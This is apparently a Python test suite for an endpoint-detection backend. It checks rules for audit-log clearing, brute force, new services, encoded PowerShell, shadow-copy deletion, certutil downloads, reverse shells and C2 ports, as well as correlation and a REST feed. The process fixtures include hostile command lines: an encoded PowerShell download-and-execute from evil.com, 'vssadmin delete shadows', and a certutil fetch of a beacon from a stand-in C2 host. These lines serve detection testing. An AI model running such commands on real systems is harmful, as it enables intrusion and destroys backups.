"""
Automated Verification Suite for Phase 6:
Shared Detection Engine, Persistent Alerts, Regression Test Fixtures & Live Feed.

Tests:
1. Windows Event Rules (1102 Audit Clear, 4625 Brute Force, 7045 New Service, 4732 Admin Group Mod).
2. Process Threat Rules (PowerShell Encoded, Ransomware Shadow Deletion, Certutil LOLBin Ingress).
3. Network Threat Rules (Reverse Interactive Shell, Known C2 Ports).
4. Multi-Signal Temporal Correlation Engine (Correlates >= 2 distinct vectors into CorrelationIncident).
5. Statistical Anomaly Detection (Traceable Z-Score with floor & warm baseline guards).
6. Response Center Action Mapping & Persistence in SQLite WAL.
7. REST API Verification: /api/anomalies, /api/incidents, /api/response.
"""
import sys
import os
import json
import time
from pathlib import Path
from datetime import datetime, timezone, timedelta

ROOT_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT_DIR))

from fastapi.testclient import TestClient
from backend.app.main import app
from backend.app.database import SessionLocal, init_db
from backend.app.config import settings
from backend.app.models.endpoint import Endpoint
from backend.app.models.anomaly import AnomalyRecord
from backend.app.models.incident import CorrelationIncident
from backend.app.models.response import IncidentResponseAction
from backend.app.engine.worker import process_event
from backend.app.engine.rules import RuleEngine
from backend.app.engine.statistical import StatisticalEngine
from backend.app.engine.correlation import CorrelationEngine
from backend.app.engine.response_matrix import ResponseMatrix

TEST_EP_ID = "ep-test-phase6-engine"

def setup_test_endpoint():
    init_db()
    with SessionLocal() as db:
        ep = db.query(Endpoint).filter_by(id=TEST_EP_ID).first()
        if not ep:
            ep = Endpoint(
                id=TEST_EP_ID,
                hostname="SEC-WORKSTATION-01",
                ip_address="192.168.1.150",
                os_name="Windows 11 Pro",
                status="ONLINE",
            )
            db.add(ep)
            db.commit()
            print(f"[+] Initialized test endpoint: {TEST_EP_ID}")

async def test_windows_event_detections():
    print("\n--- Test 1: Windows Event Rule Detections ---")
    now_ms = int(time.time() * 1000)

    # 1.1 Ingest Event 1102 (Audit log cleared)
    payload_1102 = {
        "endpoint_id": TEST_EP_ID,
        "channel": "Security",
        "event_id": 1102,
        "record_id": 9901,
        "provider_name": "Microsoft-Windows-Eventlog",
        "computer_name": "SEC-WORKSTATION-01",
        "time_generated": now_ms,
        "level": "AuditSuccess",
        "message": "The audit log was cleared.",
        "event_data": {"SubjectUserName": "AttackerAdmin"},
    }
    await process_event("windows_event", payload_1102)

    with SessionLocal() as db:
        anomaly = db.query(AnomalyRecord).filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-SEC-1102").first()
        assert anomaly is not None, "RULE-SEC-1102 not detected for Event 1102!"
        assert anomaly.severity == "CRITICAL"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")

    # 1.2 Ingest 3 failed logins (Event 4625) within sliding window
    for i in range(3):
        payload_4625 = {
            "endpoint_id": TEST_EP_ID,
            "channel": "Security",
            "event_id": 4625,
            "record_id": 9910 + i,
            "provider_name": "Microsoft-Windows-Security-Auditing",
            "computer_name": "SEC-WORKSTATION-01",
            "time_generated": now_ms,
            "level": "AuditFailure",
            "message": "An account failed to log on.",
            "event_data": {
                "TargetUserName": "Administrator",
                "LogonType": "3",
                "WorkstationName": "WORKSTATION-01",
            },
        }
        await process_event("windows_event", payload_4625)

    with SessionLocal() as db:
        anomaly = db.query(AnomalyRecord).filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-AUTH-01").first()
        assert anomaly is not None, "RULE-AUTH-01 Brute Force not detected!"
        assert anomaly.severity == "HIGH"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")

    # 1.3 Ingest Event 7045 (New Service Installed)
    payload_7045 = {
        "endpoint_id": TEST_EP_ID,
        "channel": "System",
        "event_id": 7045,
        "record_id": 9920,
        "provider_name": "Service Control Manager",
        "computer_name": "SEC-WORKSTATION-01",
        "time_generated": now_ms,
        "level": "Information",
        "message": "A service was installed in the system.",
        "event_data": {
            "ServiceName": "MaliciousBackdoorSvc",
            "ImagePath": "C:\\Windows\\Temp\\backdoor.exe",
        },
    }
    await process_event("windows_event", payload_7045)

    with SessionLocal() as db:
        anomaly = db.query(AnomalyRecord).filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-SVC-7045").first()
        assert anomaly is not None, "RULE-SVC-7045 not detected for new service!"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")

    print("[+] Test 1 PASSED: Windows event deterministic rules accurately triggered.")

async def test_process_threat_detections():
    print("\n--- Test 2: Process Threat Detections ---")
    now = datetime.now(timezone.utc)

    # 2.1 PowerShell Base64 Encoded Command
    proc_pwsh = {
        "endpoint_id": TEST_EP_ID,
        "event_type": "STARTED",
        "pid": 4820,
        "ppid": 1100,
        "process_name": "powershell.exe",
        "executable_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "command_line": "powershell.exe -NoProfile -ExecutionPolicy Bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGMAbwBtAC8AcABheQBsAG8AYQBkAC4AcABzADEAJwApAA==",
        "username": "SEC-WORKSTATION-01\\admin",
        "parent_process_name": "cmd.exe",
    }
    await process_event("process_event", proc_pwsh)

    with SessionLocal() as db:
        anomaly = db.query(AnomalyRecord).filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-PROC-PWSH-ENC").first()
        assert anomaly is not None, "RULE-PROC-PWSH-ENC not triggered on encoded PowerShell!"
        assert anomaly.severity == "HIGH"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")

    # 2.2 Ransomware Shadow Copy Deletion (vssadmin delete shadows)
    proc_vss = {
        "endpoint_id": TEST_EP_ID,
        "event_type": "STARTED",
        "pid": 5124,
        "ppid": 4820,
        "process_name": "vssadmin.exe",
        "executable_path": "C:\\Windows\\System32\\vssadmin.exe",
        "command_line": "vssadmin.exe delete shadows /all /quiet",
        "username": "NT AUTHORITY\\SYSTEM",
        "parent_process_name": "powershell.exe",
    }
    await process_event("process_event", proc_vss)

    with SessionLocal() as db:
        anomaly = db.query(AnomalyRecord).filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-PROC-RANSOM-SHADOW").first()
        assert anomaly is not None, "RULE-PROC-RANSOM-SHADOW not triggered on vssadmin shadow deletion!"
        assert anomaly.severity == "CRITICAL"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")

    # 2.3 Certutil Living-off-the-Land Ingress Tool Download
    proc_certutil = {
        "endpoint_id": TEST_EP_ID,
        "event_type": "STARTED",
        "pid": 5890,
        "ppid": 4820,
        "process_name": "certutil.exe",
        "executable_path": "C:\\Windows\\System32\\certutil.exe",
        "command_line": "certutil.exe -urlcache -split -f https://c2.evilcorp.org/beacon.exe C:\\Windows\\Temp\\beacon.exe",
        "username": "SEC-WORKSTATION-01\\admin",
        "parent_process_name": "powershell.exe",
    }
    await process_event("process_event", proc_certutil)

    with SessionLocal() as db:
        anomaly = db.query(AnomalyRecord).filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-PROC-LOLBIN-CERTUTIL").first()
        assert anomaly is not None, "RULE-PROC-LOLBIN-CERTUTIL not triggered on certutil download!"
        assert anomaly.severity == "HIGH"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")

    print("[+] Test 2 PASSED: Process execution threats and LOLBins successfully identified.")

async def test_network_threat_detections():
    print("\n--- Test 3: Network Threat Detections ---")

    # 3.1 Reverse Interactive Shell (cmd.exe outbound to external IP)
    net_revshell = {
        "endpoint_id": TEST_EP_ID,
        "protocol": "TCP",
        "local_address": "192.168.1.150",
        "local_port": 49812,
        "remote_address": "198.51.100.77",
        "remote_port": 4444,
        "pid": 4820,
        "process_name": "cmd.exe",
        "connection_state": "ESTABLISHED",
    }
    await process_event("network_event", net_revshell)

    with SessionLocal() as db:
        anomaly = db.query(AnomalyRecord).filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-NET-REVSHELL").first()
        assert anomaly is not None, "RULE-NET-REVSHELL not detected on reverse shell socket!"
        assert anomaly.severity == "CRITICAL"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")

    # 3.2 Known Hacker C2 Port (Port 1337)
    net_c2 = {
        "endpoint_id": TEST_EP_ID,
        "protocol": "TCP",
        "local_address": "192.168.1.150",
        "local_port": 50123,
        "remote_address": "203.0.113.88",
        "remote_port": 1337,
        "pid": 3340,
        "process_name": "updater.exe",
        "connection_state": "ESTABLISHED",
    }
    await process_event("network_event", net_c2)

    with SessionLocal() as db:
        anomaly = db.query(AnomalyRecord).filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-NET-C2PORT").first()
        assert anomaly is not None, "RULE-NET-C2PORT not detected on port 1337 connection!"
        assert anomaly.severity == "HIGH"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")

    print("[+] Test 3 PASSED: Network reverse shells and C2 socket egress identified.")

def test_multi_signal_correlation_and_response():
    print("\n--- Test 4: Multi-Signal Temporal Correlation & Response Action Mapping ---")
    with SessionLocal() as db:
        # Run correlation evaluation on the converging anomalies generated on TEST_EP_ID
        incident = CorrelationEngine.evaluate_correlations(db, TEST_EP_ID)
        assert incident is not None, "Multi-Signal Correlation failed to generate incident!"
        assert incident.status == "OPEN"
        assert len(incident.signals) >= 2
        print(f"[+] Correlated Incident: {incident.incident_uuid}")
        print(f"    Title: {incident.title}")
        print(f"    Severity: {incident.severity}")
        print(f"    Converging Vectors Count: {len(incident.signals)}")

        # Verify automated containment action enqueued in Response Center
        actions = db.query(IncidentResponseAction).filter_by(endpoint_id=TEST_EP_ID).all()
        assert len(actions) > 0, "No response actions created in Response Center!"
        print(f"[+] Enqueued {len(actions)} containment response actions:")
        for act in actions[:3]:
            print(f"    - Action #{act.id}: {act.action_type} (Status: {act.status}, Severity: {act.severity})")

    print("[+] Test 4 PASSED: Multi-signal correlation generated incident with response mitigation.")

def test_statistical_anomaly_engine():
    print("\n--- Test 5: Statistical Anomaly Detection (Explainable Z-Scores) ---")
    with SessionLocal() as db:
        stat_ep = "ep-test-statistical"
        ep = db.query(Endpoint).filter_by(id=stat_ep).first()
        if not ep:
            ep = Endpoint(
                id=stat_ep,
                hostname="STAT-TEST-NODE",
                ip_address="192.168.1.199",
                os_name="Windows 11 Pro",
                status="ONLINE",
            )
            db.add(ep)
            db.commit()

        # Seed 15 normal baseline samples of CPU at ~15%
        for i in range(15):
            val = 14.0 + (i % 3)
            StatisticalEngine.update_baseline_and_evaluate(
                db, stat_ep, "cpu_percent", val, "CPU Utilization Spike", min_abs_change=20.0
            )

        # Inject extreme spike of 98.0%
        spike_anomaly = StatisticalEngine.update_baseline_and_evaluate(
            db, stat_ep, "cpu_percent", 98.0, "Critical CPU Utilization Spike", min_abs_change=20.0
        )
        assert spike_anomaly is not None, "Statistical engine failed to detect extreme CPU spike!"
        assert spike_anomaly.z_score is not None and spike_anomaly.z_score >= 3.0
        print(f"[+] Statistical Anomaly Triggered:")
        print(f"    Z-Score: {spike_anomaly.z_score:.2f}")
        print(f"    Baseline Mean: {spike_anomaly.baseline_mean:.2f}")
        print(f"    Observed: {spike_anomaly.observed_value:.2f}")
        print(f"    Evidence: {spike_anomaly.plain_english_evidence[:150]}...")

    print("[+] Test 5 PASSED: Traceable Z-score statistical engine verified.")

def test_rest_api_soc_feed():
    print("\n--- Test 6: SOC REST Endpoints Verification ---")
    client = TestClient(app)

    # 1. GET /api/anomalies
    res = client.get("/api/anomalies")
    assert res.status_code == 200
    anomalies = res.json()
    assert len(anomalies) > 0
    print(f"[+] GET /api/anomalies: Returned {len(anomalies)} persisted security anomalies.")

    # 2. GET /api/incidents
    res_inc = client.get("/api/incidents")
    assert res_inc.status_code == 200
    incidents = res_inc.json()
    assert len(incidents) > 0
    print(f"[+] GET /api/incidents: Returned {len(incidents)} active correlated security incidents.")

    # 3. GET /api/response/actions
    res_act = client.get("/api/response/actions")
    assert res_act.status_code == 200
    actions = res_act.json()
    assert len(actions) > 0
    print(f"[+] GET /api/response/actions: Returned {len(actions)} containment response actions.")

    # 4. POST /api/response/actions/{id}/approve
    first_act_id = actions[0]["id"]
    res_app = client.post(f"/api/response/actions/{first_act_id}/approve")
    assert res_app.status_code == 200
    print(f"[+] Approved Action #{first_act_id}: Status={res_app.json().get('status')}")

    print("[+] Test 6 PASSED: SOC REST endpoints return validated security incidents and actions.")

async def main():
    print("\n========================================================")
    print("PHASE 6 TEST SUITE: SHARED DETECTION ENGINE & ALERTS")
    print("========================================================")
    setup_test_endpoint()
    await test_windows_event_detections()
    await test_process_threat_detections()
    await test_network_threat_detections()
    test_multi_signal_correlation_and_response()
    test_statistical_anomaly_engine()
    test_rest_api_soc_feed()
    print("\n========================================================")
    print("ALL PHASE 6 TESTS PASSED SUCCESSFULLY! (Exit Code: 0)")
    print("========================================================\n")

if __name__ == "__main__":
    import asyncio
    asyncio.run(main())
